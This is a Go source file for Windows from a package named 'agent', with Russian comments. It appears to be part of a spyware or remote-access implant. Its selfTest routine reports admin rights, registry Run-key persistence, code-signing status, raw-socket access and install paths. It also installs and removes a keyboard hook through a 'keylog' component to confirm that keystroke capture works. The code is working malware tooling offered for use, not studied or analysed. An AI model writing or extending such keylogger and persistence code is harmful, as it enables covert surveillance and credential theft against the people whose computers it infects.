//go:build windows

package agent

// Самодиагностика: права, каталоги, персистентность, хуки, сокеты, подпись.

import (
	"net"
	"os"
	"path/filepath"
	"time"
)

func selfTest() (map[string]any, error) {
	res := map[string]any{}
	res["admin"] = isAdmin()
	if d, err := appDataDir(); err == nil {
		res["appdata_writable"] = err == nil && d != ""
	} else {
		res["appdata_writable"] = false
	}
	res["state"] = statePath()
	res["run_key"] = !runMissing()
	if sig, err := signatureInfo(); err == nil {
		res["signed"] = sig["signed"]
	}
	// сырой сокет
	if pc, err := net.ListenPacket("ip4:udp", "0.0.0.0"); err == nil {
		res["raw_socket"] = true
		_ = pc.Close()
	} else {
		res["raw_socket"] = false
		res["raw_err"] = err.Error()
	}
	// дисковое место
	if mb, err := freeTempMB(); err == nil {
		res["temp_free_mb"] = mb
	}
	// хук клавиш: ставим и снимаем, если ещё нет
	was := keylogRunning()
	if !was {
		if err := keylog.start(); err == nil {
			time.Sleep(50 * time.Millisecond)
			keylog.stop()
			res["keyhook"] = true
		} else {
			res["keyhook"] = false
			res["keyhook_err"] = err.Error()
		}
	} else {
		res["keyhook"] = true
	}
	// каталог установки
	if d, err := installDir(); err == nil {
		res["install_dir"] = d
	}
	_, err := os.Stat(filepath.Join(os.Getenv("USERPROFILE"), "Desktop"))
	res["desktop"] = err == nil
	return res, nil
}

func keylogRunning() bool {
	keylog.mu.Lock()
	defer keylog.mu.Unlock()
	return keylog.running
}
